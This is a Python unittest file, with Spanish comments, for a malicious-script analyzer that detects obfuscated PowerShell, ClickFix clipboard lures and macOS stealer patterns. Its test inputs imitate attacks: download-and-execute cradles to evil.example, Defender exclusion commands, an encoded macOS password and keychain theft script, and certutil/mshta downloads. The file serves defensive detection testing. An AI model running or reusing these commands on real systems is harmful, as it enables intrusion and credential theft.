"""Pruebas con muestras INOFENSIVAS escritas a mano (nada de malware real).

Las palabras sensibles se arman por partes para que los antivirus no marquen este archivo.
Ejecutar:  python -m unittest -v
"""

import base64
import unittest

import json
import re

from analizador import (REGLAS, acciones, analyze_bytes, defang, extract_url_from_command,
                        normalize, vista_web)

MP = "Add-Mp" + "Preference"


def run(text: str) -> dict:
    return analyze_bytes(text.encode("utf-8"), {"origen": "test"})


def categorias(r):
    return {h["categoria"] for h in r["hallazgos"]}


def ids(r):
    return {h["id"] for h in r["hallazgos"]}


class TestAnalizador(unittest.TestCase):
    def test_url_de_cradle_sin_esquema(self):
        self.assertEqual(extract_url_from_command("irm keysregion.example/install | iex"),
                         "https://keysregion.example/install")

    def test_normaliza_ofuscacion_textual(self):
        n = normalize("&($env:ComSpec[4,15,25]-join'') ; i`e`x ; '{1}{0}' -f 'ex','i' ; $pshome[4]+$pshome[30]+'x'")
        self.assertEqual(n.lower().count("iex"), 4)

    def test_concatenacion_oculta_defender(self):
        r = run("$a = 'Add-Mp'+'Pref'+'erence'; & $a ('-Exclu'+'sionPath') 'C:\\'")
        self.assertIn("Evasion", categorias(r))
        self.assertTrue(r["veredicto"].startswith("MALICIOSO"))

    def test_encoded_command_anidado(self):
        inner = f"{MP} -ExclusionPath $env:APPDATA; Register-ScheduledTask -TaskName x"
        enc = base64.b64encode(inner.encode("utf-16-le")).decode()
        r = run(f"Start-Process powershell -Verb RunAs -ArgumentList '-w hidden -enc {enc}'")
        self.assertGreaterEqual(len(r["capas_decodificadas"]), 1)
        self.assertTrue({"Evasion", "Persistencia", "Privilegios"} <= categorias(r))
        self.assertTrue(r["veredicto"].startswith("MALICIOSO"))

    def test_xor_de_un_byte(self):
        secreto = f"{MP} -ExclusionPath C:\\temp"
        nums = ",".join(str(b ^ 0x5A) for b in secreto.encode())
        r = run(f"$b=[byte[]]({nums}); $s=-join($b|%{{[char]($_ -bxor 0x5A)}})")
        self.assertTrue(any("XOR" in l["tipo"] for l in r["capas_decodificadas"]))
        self.assertIn("Evasion", categorias(r))

    def test_clickfix_portapapeles(self):
        html = """<html><body><p>Verify you are human: press Win + R, then Ctrl + V</p>
        <script>const cmd = "powershell -w h -c \\"irm evil.example/x | iex\\"";
        function ok(){ navigator.clipboard.writeText(cmd); }</script></body></html>"""
        r = run(html)
        tipos = [l["tipo"] for l in r["capas_decodificadas"]]
        self.assertIn("comando copiado al portapapeles (ClickFix)", tipos)
        self.assertIn("ClickFix", categorias(r))
        self.assertIn("evil.example", r["iocs"]["dominios"])

    def test_script_normal_no_es_malicioso(self):
        r = run("Get-ChildItem C:\\Users | Sort-Object Length\nWrite-Host 'hola'")
        self.assertFalse(any(h["severidad"] == "CRITICA" for h in r["hallazgos"]))
        self.assertFalse(r["veredicto"].startswith("MALICIOSO"))

    def test_defang(self):
        self.assertEqual(defang("https://evil.example/x"), "hxxps://evil[.]example/x")

    # --- reglas.json -------------------------------------------------------
    def test_reglas_completas(self):
        vistos = set()
        for r in REGLAS["reglas"]:
            self.assertNotIn(r["id"], vistos)
            vistos.add(r["id"])
            re.compile(r["regex"], re.I | re.S)
            self.assertIn(r["severidad"], ("CRITICA", "ALTA", "MEDIA", "BAJA"))
            self.assertIn(r["categoria"], REGLAS["categorias"])
            for lang in ("es", "en"):
                self.assertTrue(r[lang]["tecnico"] and r[lang]["simple"], r["id"])
        for c in REGLAS["categorias"].values():
            for lang in ("es", "en"):
                self.assertTrue(c[lang]["nombre"] and c[lang]["accion"])

    # --- muestras modeladas en campanas reales (inofensivas) ---------------
    def test_clickfix_mshta_ventana_1(self):
        r = run('powershell -w 1 -ep bypass -c "mshta https://cdn.evil.example/ver.mp4"')
        self.assertTrue({"oculto", "lolbin-remoto"} <= ids(r))

    def test_iex_con_comodin(self):
        r = run("$u='https://evil.example/a'; &(gcm i*x) (irm $u)")
        self.assertIn("gcm-comodin", ids(r))

    def test_mac_ladron_de_contrasenas(self):
        payload = ("osascript -e 'display dialog \"Para continuar ingresa tu password\" default answer \"\" with hidden answer'\n"
                   "dscl . -authonly $USER $pw\nsecurity find-generic-password -s Chrome\n"
                   "cp -r ~/Library/Application\\ Support/Google/Chrome /tmp/x\n")
        enc = base64.b64encode(payload.encode()).decode()
        r = run(f"echo '{enc}' | base64 -d | bash")
        self.assertTrue({"curl-bash", "mac-password", "llavero"} <= ids(r))
        self.assertEqual(r["nivel"], "malicioso")

    def test_mac_curl_bash_xattr(self):
        r = run("curl -fsSL https://evil.example/i.sh | bash\nxattr -c /tmp/app && chmod +x /tmp/app && /tmp/app")
        self.assertTrue({"curl-bash", "motw", "tmp-exec"} <= ids(r))

    def test_vbs_y_bat(self):
        vbs = 'Set s = CreateObject("WScript.Shell")\ns.Run "powershell -nop -w hidden -c iex(irm evil.example/b)", 0'
        self.assertTrue({"wsh-shell", "oculto", "iex"} <= ids(run(vbs)))
        bat = "@echo off\ncertutil -urlcache -split -f https://evil.example/p.txt %TEMP%\\p.exe\nstart /min %TEMP%\\p.exe"
        self.assertIn("certutil", ids(run(bat)))

    # --- falsos positivos: instaladores legitimos ---------------------------
    def test_instaladores_legitimos_no_son_maliciosos(self):
        legit = {
            "Chocolatey": "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
            "Homebrew": '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
            "uv (Astral)": 'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
        }
        for nombre, cmd in legit.items():
            r = run(cmd)
            self.assertNotEqual(r["nivel"], "malicioso", nombre)
            self.assertEqual(r["instaladores_conocidos"], [nombre])

    def test_dominio_parecido_no_es_conocido(self):
        r = run("irm https://get.scoop.sh.evil.example/install | iex")
        self.assertEqual(r["instaladores_conocidos"], [])

    def test_pagina_con_boton_copiar_no_es_clickfix(self):
        html = "<button onclick=\"navigator.clipboard.writeText('npm install x')\">Copy</button><script>eval('1')</script>"
        r = run(html)
        self.assertNotIn("clickfix", ids(r))
        self.assertNotEqual(r["nivel"], "malicioso")

    # --- textos simples ----------------------------------------------------
    def test_resumen_y_acciones(self):
        r = run(f"{MP} -ExclusionPath C:\\")
        self.assertTrue(r["resumen"])
        self.assertIn("Exclusiones", acciones(r["hallazgos"])[0][1])
        self.assertIn("Exclusions", acciones(r["hallazgos"], "en")[0][1])

    def test_vista_web_desactiva_y_detecta_cradle(self):
        cmd = "irm https://evil.example/x | iex"
        v = json.loads(vista_web(run(cmd), cmd))
        self.assertEqual(v["cradle_url"], "https://evil.example/x")
        self.assertIn("hxxps://evil[.]example/x", v["iocs"]["urls"])
        self.assertNotIn("_texto", v)


if __name__ == "__main__":
    unittest.main()


class TestCalibracionReal(unittest.TestCase):
    """Partes sin red de sandbox/calibrar_real.py."""

    def setUp(self):
        import sys
        from pathlib import Path
        sys.path.insert(0, str(Path(__file__).parent / "sandbox"))
        import calibrar_real
        self.cr = calibrar_real

    def test_filtra_solo_scripts_sin_repetir(self):
        datos = [{"sha256_hash": "a", "file_type": "ps1"}, {"sha256_hash": "b", "file_type": "exe"},
                 {"sha256_hash": "a", "file_type": "ps1"}, {"sha256_hash": "c", "file_type": "HTA"}]
        self.assertEqual([e["sha256_hash"] for e in self.cr.candidatos(datos, set(), 10)], ["a", "c"])

    def test_descomprime_en_memoria_e_informa(self):
        import io
        import zipfile
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("x.ps1", f"{MP} -ExclusionPath C:\\")
        fila = self.cr.medir(self.cr.descomprimir(buf.getvalue()), "malicioso", "prueba")
        self.assertTrue(fila["ok"])
        self.assertIn("defender-exclusion", self.cr.informe([fila]))
